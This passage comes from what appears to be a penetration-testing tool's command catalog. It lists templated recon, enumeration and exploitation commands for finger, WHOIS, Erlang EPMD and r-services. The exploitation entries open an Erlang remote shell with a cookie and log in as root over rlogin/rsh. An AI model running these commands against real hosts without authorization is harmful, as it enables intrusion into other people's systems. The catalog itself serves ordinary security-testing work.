      { name: 'finger-user-enum', cmd: 'finger-user-enum.pl -U /usr/share/seclists/Usernames/top-usernames-shortlist.txt -t {{target}}', desc: 'Finger user enumeration', source: 'hacktricks' },
    ],
  },

  'whois': {
    reconnaissance: [
      { name: 'WHOIS domain', cmd: 'whois {{domain}}', desc: 'Domain WHOIS lookup', source: 'hacktricks' },
      { name: 'WHOIS IP', cmd: 'whois {{ip}}', desc: 'IP WHOIS lookup', source: 'hacktricks' },
    ],
  },

  'epmd-erlang': {
    reconnaissance: [
      { name: 'Nmap EPMD', cmd: 'nmap -sV -p 4369 {{target}}', desc: 'Erlang EPMD detection', source: 'nmap-docs' },
    ],
    enumeration: [
      { name: 'EPMD names', cmd: 'epmd -names -host {{target}}', desc: 'List Erlang node names', source: 'hacktricks' },
      { name: 'Nmap EPMD', cmd: 'nmap --script epmd-info -p 4369 {{target}}', desc: 'EPMD info via Nmap', source: 'nmap-docs' },
    ],
    exploitation: [
      { name: 'Erlang cookie brute', cmd: 'erl -name attacker@{{lhost}} -setcookie {{cookie}} -remsh {{node}}@{{target}}', desc: 'Connect to Erlang node with cookie', source: 'hacktricks' },
    ],
  },

  'r-services': {
    reconnaissance: [
      { name: 'Nmap R-services', cmd: 'nmap -sV -p 512,513,514 {{target}}', desc: 'rexec/rlogin/rsh detection', source: 'nmap-docs' },
    ],
    exploitation: [
      { name: 'rlogin', cmd: 'rlogin -l root {{target}}', desc: 'rlogin as root (trusts .rhosts)', source: 'hacktricks' },
      { name: 'rsh', cmd: 'rsh {{target}} -l root id', desc: 'Remote shell command execution', source: 'hacktricks' },
      { name: 'rwho', cmd: 'rwho -a', desc: 'List users on remote machine', source: 'hacktricks' },
    ],
  },
};
